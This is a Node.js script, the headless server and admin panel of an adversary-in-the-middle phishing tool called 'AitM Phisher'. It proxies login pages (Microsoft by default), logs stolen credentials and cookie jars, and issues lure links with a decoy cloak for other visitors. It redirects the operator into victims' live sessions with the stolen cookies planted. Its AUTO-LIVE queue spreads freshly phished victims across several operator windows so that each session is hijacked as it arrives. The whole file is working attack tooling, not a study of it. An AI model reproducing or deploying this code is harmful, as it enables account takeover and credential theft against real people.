'use strict';

// Headless runner: same Engine as the Electron app, no GUI.
//
//   node scripts/serve.cjs
//
// Listens on the configured http/https ports (80/443) via the engine, and runs
// a tiny admin server on 127.0.0.1:$AITM_ADMIN_PORT (default 8787). Reach it
// over SSH:
//
//   ssh -L 8787:127.0.0.1:8787 user@vps
//   # then open http://localhost:8787 on your laptop
//
// The admin page lists captured sessions and has a one-click "Open live
// session" (it 302s your browser into the planted-cookie session).
//
// Data lives in $AITM_HOME (default ~/.config/aitm-phisher). Override the ports
// with AITM_HTTP_PORT / AITM_HTTPS_PORT.

const fs = require('fs');
const path = require('path');
const http = require('http');
const { Engine } = require('../src/main/engine');
const { dataRoot, dataDir, certDir } = require('../src/main/paths');

const ROOT = path.resolve(__dirname, '..');
const DATA = dataDir();
const SETUP_FILE = path.join(DATA, 'setup.json');
const ADMIN_PORT = Number(process.env.AITM_ADMIN_PORT) || 8787;
const ADMIN_BIND = process.env.AITM_ADMIN_BIND || '127.0.0.1';

// First run: write a template so the operator just edits it.
if (!fs.existsSync(SETUP_FILE)) {
  fs.mkdirSync(DATA, { recursive: true });
  const template = {
    completed: true,
    baseDomain: 'example.com',
    httpPort: Number(process.env.AITM_HTTP_PORT) || 80,
    httpsPort: Number(process.env.AITM_HTTPS_PORT) || 443,
    livePort: 8443,
    certMode: 'acme',
    acmeChallenge: 'dns-01',
    acmeStaging: false,
    acmeEmail: '',
    setupNote: 'edit baseDomain, run scripts/cf-setup.cjs + scripts/issue-cert.cjs, then restart'
  };
  fs.writeFileSync(SETUP_FILE, JSON.stringify(template, null, 2));
  console.log(`wrote ${SETUP_FILE} — edit baseDomain, then re-run.`);
}
const setup = JSON.parse(fs.readFileSync(SETUP_FILE, 'utf8'));

const engine = new Engine({
  root: ROOT,
  dataDir: DATA,
  certDir: certDir(),
  phishletDir: path.join(ROOT, 'phishlets'),
  baseDomain: setup.baseDomain,
  httpPort: Number(process.env.AITM_HTTP_PORT) || setup.httpPort,
  httpsPort: Number(process.env.AITM_HTTPS_PORT) || setup.httpsPort,
  openExternal: (url) => console.log(`[open-live] ${url}`),
  safeStorage: null // no OS keychain headless; device-code key falls back to raw
});

function ts() { return new Date().toISOString().replace('T', ' ').slice(0, 19); }

engine.on('log', (e) => {
  const msg = e && (e.message || e.detail || e.type);
  if (msg) console.log(`${ts()} [${e.type || 'log'}] ${typeof msg === 'string' ? msg : JSON.stringify(msg)}`);
});
engine.on('capture', (c) => {
  if (c && c.kind === 'credential') console.log(`${ts()} [creds] ${c.name} = ${c.value}`);
});
engine.on('sessions', (list) => {
  if (Array.isArray(list) && list.length) console.log(`${ts()} [sessions] ${list.length} total`);
});
engine.on('cert', (c) => console.log(`${ts()} [cert] installed ${c && c.domain}`));

// ---------------------------------------------------------------- admin UI

// AUTO-LIVE claim ledger: sessionId -> { viewer, at }. In-memory on purpose.
const claims = new Map();

function esc(s) {
  return String(s == null ? '' : s).replace(/[&<>"]/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[ch]));
}
function when(ms) {
  if (!ms) return '';
  try { return new Date(Number(ms)).toISOString().replace('T', ' ').slice(0, 19); } catch (e) { return ''; }
}

function page() {
  const st = engine.status();
  const sessions = (() => { try { return engine.listSessions(200, 0); } catch (e) { return []; } })();
  const livePort = setup.livePort || '(ephemeral)';
  const rows = sessions.map((s) => `
    <tr data-sid="${esc(s.id)}"${s.hasCreds ? ' class="has-creds"' : ''}>
      <td class="mono row-toggle">${esc(String(s.id).slice(0, 8))}</td>
      <td>${esc(s.phishlet)}</td>
      <td>${esc(s.host || s.username || s.upn || '')}</td>
      <td>${s.hasCreds ? '<span class=ok>yes</span>' : '<span class=dim>no</span>'}</td>
      <td class="mono dim">${esc(when(s.last_seen || s.first_seen))}</td>
      <td><a class="btn" href="/live/${encodeURIComponent(s.id)}">Open live</a></td>
    </tr>`).join('');

  let lureRows = '';
  try {
    lureRows = engine.listLures().map((l) => `
    <tr>
      <td>${esc(l.label)}</td>
      <td>${esc(l.phishlet)}</td>
      <td class="mono"><a href="${esc(l.url)}" style="color:#8ab4ff">${esc(l.url)}</a></td>
      <td><a class="btn ghost" href="/lure/revoke?token=${encodeURIComponent(l.token)}">Revoke</a></td>
    </tr>`).join('');
  } catch (e) { lureRows = ''; }
  const lureSection = `
  <h2>Lures</h2>
  <form method="get" action="/lure/new" class="lure-form">
    <input type="hidden" name="label" value="admin">
    <button class="btn" type="submit">New lure (microsoft)</button>
  </form>
  <table><thead><tr><th>label</th><th>phishlet</th><th>victim URL</th><th></th></tr></thead>
  <tbody>${lureRows || '<tr><td colspan="4" class="empty">no lures yet - click the button above</td></tr>'}</tbody></table>`;

  return `<!doctype html><html><head><meta charset="utf-8">
  <title>AitM Phisher — admin</title>
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <style>
    body{font:14px/1.45 -apple-system,Segoe UI,Roboto,sans-serif;background:#0f1115;color:#e6e8ec;margin:0;padding:24px}
    h1{font-size:18px;margin:0 0 4px}
    h2{font-size:14px;margin:22px 0 10px;color:#c8ced8}
    .lure-form{margin:10px 0}
    .sub{color:#8b93a1;margin-bottom:18px}
    .meta{display:flex;gap:18px;flex-wrap:wrap;margin:14px 0 22px;align-items:center}
    .meta div{background:#171a21;border:1px solid #232833;border-radius:8px;padding:8px 12px}
    .meta b{display:block;color:#8b93a1;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.04em}
    table{border-collapse:collapse;width:100%;background:#141821;border:1px solid #232833;border-radius:8px;overflow:hidden}
    th,td{text-align:left;padding:9px 12px;border-bottom:1px solid #1d222c}
    th{color:#8b93a1;font-size:11px;text-transform:uppercase;letter-spacing:.04em}
    tr:last-child td{border-bottom:0}
    .mono{font-family:ui-monospace,SFMono-Regular,Menlo,monospace}
    .dim{color:#6b7486}.ok{color:#39d98a;font-weight:600}
    .btn{display:inline-block;background:#2b6cff;color:#fff;text-decoration:none;padding:5px 11px;border-radius:6px;font-size:12px;border:0;cursor:pointer}
    .btn.ghost{background:transparent;border:1px solid #39404f;color:#aab3c2}
    .btn:hover{background:#3f7bff}
    .empty{color:#6b7486;padding:22px;text-align:center}
    code{background:#1b202a;padding:2px 6px;border-radius:5px}
    tr.has-creds td:first-child{box-shadow:inset 3px 0 0 #39d98a}
    tr[data-sid]{cursor:pointer}
    tr[data-sid]:hover td{background:#181d27}
    tr.drawer > td{padding:0;background:#10141b}
    .drawer{display:none;padding:14px 18px}
    .drawer.open{display:block}
    .drawer h3{font-size:12px;margin:12px 0 6px;color:#8b93a1;text-transform:uppercase;letter-spacing:.04em}
    .kv{display:grid;grid-template-columns:max-content 1fr;gap:2px 14px;font-family:ui-monospace,Menlo,monospace;font-size:12px}
    .kv span:nth-child(odd){color:#8ab4ff}
    .cookie{white-space:pre-wrap;word-break:break-all;background:#1b202a;border-radius:6px;padding:8px 10px;font-family:ui-monospace,Menlo,monospace;font-size:11px;color:#a8b1c0;max-height:180px;overflow:auto}
    .cookie b{color:#d8dee8}
    .badge{display:inline-block;font-size:10px;background:#20262f;border-radius:4px;padding:1px 6px;margin-right:5px;color:#9aa3b2}
    .toggle{display:flex;align-items:center;gap:10px;background:#171a21;border:1px solid #232833;border-radius:8px;padding:8px 14px;cursor:pointer;user-select:none}
    .toggle input{accent-color:#2b6cff}
    .viewer{display:flex;align-items:center;gap:6px;background:#171a21;border:1px solid #232833;border-radius:8px;padding:8px 14px;font-size:12px}
    .vin{background:#10141b;border:1px solid #2a3040;color:#e6e8ec;border-radius:6px;padding:4px 8px;width:90px;font-size:12px}
    .live-dot{width:8px;height:8px;border-radius:50%;background:#39d98a;display:inline-block;margin-right:6px;animation:pulse 1.6s infinite}
    @keyframes pulse{0%,100%{opacity:1}50%{opacity:.35}}
    .flash{animation:rowflash 2.5s ease-out}
    @keyframes rowflash{0%{background:#1d3a2a}100%{background:transparent}}
    .toast{position:fixed;bottom:20px;right:20px;background:#1d2735;border:1px solid #2b6cff;color:#dbe4f0;padding:12px 18px;border-radius:8px;display:none;font-size:13px;z-index:9}
  </style></head><body>
  <h1>AitM Phisher</h1>
  <div class="sub">headless admin — click a session row for creds + cookies; AUTO-LIVE viewers pull victims off a shared claim queue</div>
  <div class="meta">
    <div><b>domain</b>${esc(setup.baseDomain)}</div>
    <div><b>listening</b>${st.started ? `:${st.httpsPort} / :${st.httpPort}` : 'stopped'}</div>
    <div><b>live port</b>${esc(livePort)}</div>
    <div><b>sessions</b>${sessions.length}</div>
    <label class="toggle"><input type="checkbox" id="autoplay"> <b style="display:inline">AUTO-LIVE</b><span class="dim" style="font-size:12px">steals each session as it lands — one viewer per container/window</span></label>
    <label class="viewer">viewer <input id="viewerName" class="vin" spellcheck="false"></label>
    <button class="btn ghost" id="resetClaims" title="re-announce recent creds sessions to all viewers">Reset queue</button>
  </div>
  <h2>Sessions</h2>
  <table><thead><tr><th>id</th><th>phishlet</th><th>host/user</th><th>creds</th><th>last seen</th><th></th></tr></thead>
  <tbody id="sessbody">${rows || '<tr><td colspan="6" class="empty">no sessions yet — send a victim to <code>https://' + esc(setup.baseDomain) + '/?l=...</code></td></tr>'}</tbody></table>
  ${lureSection}
  <p class="sub" style="margin-top:16px">Concurrent victims: Firefox <b>Multi-Account Containers</b> — open <code>?viewer=ffA</code> in one container tab, <code>?viewer=ffB</code> in another; each claims different victims so jars never collide. Without containers, viewers still work across separate browser profiles/windows.</p>
  <div class="toast" id="toast"></div>
  <script>
  (function(){
    const KNOWN_SKIP = null; // flags are rendered from the jar fields directly
    let autoplay = localStorage.getItem('autoplay') === '1';
    const cb = document.getElementById('autoplay');
    cb.checked = autoplay;
    cb.addEventListener('change', () => { autoplay = cb.checked; localStorage.setItem('autoplay', autoplay ? '1' : '0'); toast(autoplay ? 'AUTO-LIVE armed' : 'AUTO-LIVE off'); });
    let highestSeen = Number(localStorage.getItem('highestSeen') || 0); // legacy, unused by queue
    const toastEl = document.getElementById('toast');
    let toastTimer;
    function toast(msg){ toastEl.textContent = msg; toastEl.style.display='block'; clearTimeout(toastTimer); toastTimer=setTimeout(()=>toastEl.style.display='none',4000); }
    function escx(s){ return String(s==null?'':s).replace(/[&<>"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c])); }
    function fmtCookies(jar){
      if(!jar || !Array.isArray(jar.cookies) || !jar.cookies.length) return '<em class="dim">none</em>';
      return jar.cookies.map(c=>{
        const flags=[c.httpOnly&&'HttpOnly',c.secure&&'Secure',c.sameSite&&('SameSite='+c.sameSite)].filter(Boolean).map(f=>'<span class="badge">'+escx(f)+'</span>').join('');
        return '<div class="cookie"><b>'+escx(c.name)+'</b> = '+escx(c.value)+'\\n'+flags+' <span class="badge">'+escx(c.domain||'')+'</span></div>';
      }).join('');
    }
    function fmtCreds(d){
      const entries = Object.entries(d.credentials||{});
      if(!entries.length) return '<em class="dim">no creds captured</em>';
      return '<div class="kv">'+entries.map(([k,v])=>'<span>'+escx(k)+'</span><span>'+escx(v)+'</span>').join('')+'</div>';
    }
    async function openDrawer(tr){
      const sid = tr.dataset.sid;
      let dr = tr.nextElementSibling;
      if(dr && dr.classList.contains('drawer') && dr.classList.contains('open')){ dr.classList.remove('open'); return; }
      if(!dr || !dr.classList.contains('drawer')){
        dr = document.createElement('tr'); dr.className='drawer';
        dr.innerHTML = '<td colspan="6"><div class="drawer"><div class="dim">loading…</div></div></td>';
        tr.after(dr);
      }
      try {
        const r = await fetch('/session/'+encodeURIComponent(sid));
        if(!r.ok) throw new Error('http '+r.status);
        const d = await r.json();
        const creds = fmtCreds(d);
        const jar = d.latestCookies;
        const meta = (jar? jar.capturedAt ? 'captured '+new Date(Number(jar.capturedAt)).toLocaleString() : '' : '');
        const warn = (d.warnings&&d.warnings.length)? '<div class="dim" style="margin-top:6px">⚠ '+d.warnings.map(escx).join('<br>⚠ ')+'</div>' : '';
        dr.querySelector('.drawer').innerHTML =
          '<h3>Logins</h3>'+creds+
          '<h3>Latest cookie jar <span class="dim" style="text-transform:none;letter-spacing:0">('+((jar&&jar.cookies)||[]).length+' cookies '+escx(meta)+')</span></h3>'+
          fmtCookies(jar)+
          '<div style="margin-top:12px"><a class="btn" href="/live/'+encodeURIComponent(sid)+'">Open live session</a></div>'+warn;
      } catch(e){ dr.querySelector('.drawer').innerHTML = '<div class="dim">failed: '+escx(e.message)+'</div>'; }
      dr.classList.add('open');
    }
    document.getElementById('sessbody').addEventListener('click', (ev)=>{
      if(ev.target.closest('a')) return; // let buttons work
      const tr = ev.target.closest('tr[data-sid]');
      if(tr) openDrawer(tr);
    });
    // Viewer identity: seedable via ?viewer=name in the URL (so a Firefox
    // container tab can be given a fixed role), else remembered per container.
    let viewer = new URLSearchParams(location.search).get('viewer') || localStorage.getItem('aitm_viewer') || '';
    if (!viewer) { viewer = 'op-' + Math.random().toString(36).slice(2, 6); }
    localStorage.setItem('aitm_viewer', viewer);
    const vin = document.getElementById('viewerName');
    vin.value = viewer;
    vin.addEventListener('change', () => { viewer = vin.value.trim() || viewer; localStorage.setItem('aitm_viewer', viewer); });
    document.getElementById('resetClaims').addEventListener('click', async () => {
      await fetch('/claims/reset', { method: 'POST' });
      toast('queue reset — every viewer will re-see recent sessions');
    });
    async function poll(){
      try {
        if (!autoplay) return;
        const r = await fetch('/autoplay.json?viewer=' + encodeURIComponent(viewer));
        const fresh = await r.json();
        for (const s of fresh) {
          toast('🔴 ' + (s.host || s.id.slice(0, 8)) + ' — LIVE session opened [' + viewer + ']');
          window.open('/live/' + encodeURIComponent(s.id), '_blank');
        }
      } catch(e){ /* transient */ }
    }
    setInterval(poll, 4000);
    poll();
  })();
  </script>
  </body></html>`;
}

const admin = http.createServer(async (req, res) => {
  const u = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const send = (code, type, body) => { res.writeHead(code, { 'content-type': type, 'cache-control': 'no-store' }); res.end(body); };
  const redirect = (loc) => { res.writeHead(302, { location: loc, 'cache-control': 'no-store' }); res.end(); };

  // AUTO-LIVE queue: viewers (browser windows / Firefox containers) poll here.
  // A session is CLAIMED for the first viewer that sees it, so N concurrent
  // viewers each receive distinct victims — no double-popups, no two containers
  // fighting over the same cookie jar names. Claims live in memory only.
  if (u.pathname === '/autoplay.json') {
    const viewer = String(u.searchParams.get('viewer') || 'op1').slice(0, 40);
    const freshMin = Math.min(Math.max(Number(u.searchParams.get('fresh')) || 15, 1), 720);
    const cutoff = Date.now() - freshMin * 60000;
    const all = engine.listSessions(200, 0);
    const out = [];
    for (const s of all) {
      if (!s.hasCreds) continue;
      if (claims.has(s.id)) continue;
      const stamp = Number(s.last_seen || s.first_seen || 0);
      if (stamp < cutoff) continue;
      claims.set(s.id, { viewer, at: Date.now() });
      out.push({ id: s.id, host: s.host || '', phishlet: s.phishlet, when: stamp });
      if (out.length >= 3) break;
    }
    return send(200, 'application/json', JSON.stringify(out, null, 2));
  }
  if (u.pathname === '/claims/reset') {
    const n = claims.size;
    claims.clear();
    console.log(`${ts()} [admin] autoplay claims cleared (${n})`);
    return send(200, 'application/json', JSON.stringify({ cleared: n }, null, 2));
  }

  if (u.pathname === '/healthz') return send(200, 'text/plain', 'ok');
  if (u.pathname === '/sessions.json') return send(200, 'application/json', JSON.stringify(engine.listSessions(200, 0), null, 2));
  // Full detail for one session: credentials + latest cookie jar + warnings.
  if (u.pathname.startsWith('/session/')) {
    const id = decodeURIComponent(u.pathname.slice('/session/'.length)).replace(/\.json$/, '');
    const d = engine.sessionDetail(id);
    if (!d) return send(404, 'text/plain', `unknown session ${id}`);
    return send(200, 'application/json', JSON.stringify(d, null, 2));
  }
  // Lure management: victims need a valid `?l=` token or the cloak serves its decoy.
  if (u.pathname === '/lures.json') return send(200, 'application/json', JSON.stringify(engine.listLures(), null, 2));
  if (u.pathname === '/lure/new') {
    try {
      const names = engine.listPhishlets().loaded.map((p) => p.name);
      const phishlet = u.searchParams.get('phishlet') || (names.includes('microsoft') ? 'microsoft' : names[0]);
      const lure = engine.createLure({
        phishlet,
        path: '/',
        label: u.searchParams.get('label') || 'admin'
      });
      console.log(`${ts()} [admin] lure created for ${phishlet}: ${lure.url}`);
      return send(200, 'application/json', JSON.stringify(lure, null, 2));
    } catch (err) {
      return send(400, 'text/plain', `lure failed: ${err.message}`);
    }
  }
  if (u.pathname === '/lure/revoke') {
    const t = u.searchParams.get('token');
    if (!t) return send(400, 'text/plain', 'token required');
    return send(200, 'application/json', JSON.stringify({ revoked: engine.revokeLure(t) }));
  }
  if (u.pathname.startsWith('/live/')) {
    const id = decodeURIComponent(u.pathname.slice('/live/'.length));
    try {
      const r = await engine.openLiveSession(id);
      console.log(`${ts()} [admin] open live ${id} -> ${r.url}`);
      return redirect(r.url);
    } catch (err) {
      return send(400, 'text/plain', `could not open session ${id}: ${err.message}`);
    }
  }
  if (u.pathname === '/' || u.pathname === '') return send(200, 'text/html', page());
  // Redirect is nice-to-have; if the browser can't host-redirect, show raw
  res.writeHead(302, { location: '/' }); res.end();
});

// -------------------------------------------------------------------- boot

// Daily cert check: reissue when <30 days remain, using the DNS-01 hook. The
// CA refuses to renew earlier than ~30 days out, so this is safe to poll.
function startCertRenewal() {
  const cfOk = !!(setup.cfToken);
  const check = async () => {
    try {
      const report = engine.certReport();
      const leaf = report.find((c) => c.domain === setup.baseDomain);
      if (!leaf) return;
      if (leaf.daysLeft > 30) return;
      if (!cfOk) return console.log(`${ts()} [cert] ${leaf.domain} expires in ${leaf.daysLeft}d but no cfToken — cannot auto-renew`);
      console.log(`${ts()} [cert] renewing ${leaf.domain} (${leaf.daysLeft}d left)`);
      await engine.issueCert({ domain: setup.baseDomain, challenge: 'dns-01', staging: false });
      console.log(`${ts()} [cert] renewed`);
    } catch (err) {
      console.log(`${ts()} [cert] renewal failed: ${err.message}`);
    }
  };
  check();
  setInterval(check, 12 * 3600 * 1000); // twice a day
}

(async () => {
  console.log(`AitM Phisher (headless)  home=${dataRoot()}  domain=${setup.baseDomain}`);
  await engine.start();
  startCertRenewal();
  console.log(`${ts()} [boot] proxy listening :${engine.httpsPort} (https) and :${engine.httpPort} (http)`);
  admin.listen(ADMIN_PORT, ADMIN_BIND, () => {
    console.log(`${ts()} [boot] admin on http://${ADMIN_BIND}:${ADMIN_PORT}  (ssh -L ${ADMIN_PORT}:127.0.0.1:${ADMIN_PORT} user@host)`);
    console.log(`${ts()} [boot] live-session injector port = ${setup.livePort || 'ephemeral'} (firewall it for remote opens)`);
  });
  console.log(`${ts()} [boot] ready - send victims to https://${setup.baseDomain}/?l=...`);
})().catch((err) => {
  console.error(`${ts()} [FATAL] ${err.stack || err.message}`);
  process.exit(1);
});

let closing = false;
async function shutdown(signal) {
  if (closing) return;
  closing = true;
  console.log(`${ts()} [shutdown] ${signal}`);
  try { admin.close(); } catch (e) { /* */ }
  try { await engine.stop(); } catch (e) { /* */ }
  process.exit(0);
}
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('SIGTERM', () => shutdown('SIGTERM'));

// A malformed request on the admin port shouldn't kill the proxy.
admin.on('clientError', (err, sock) => { try { sock.destroy(); } catch (e) { /* */ } });
admin.on('error', (err) => console.error(`${ts()} [admin] ${err.message}`));
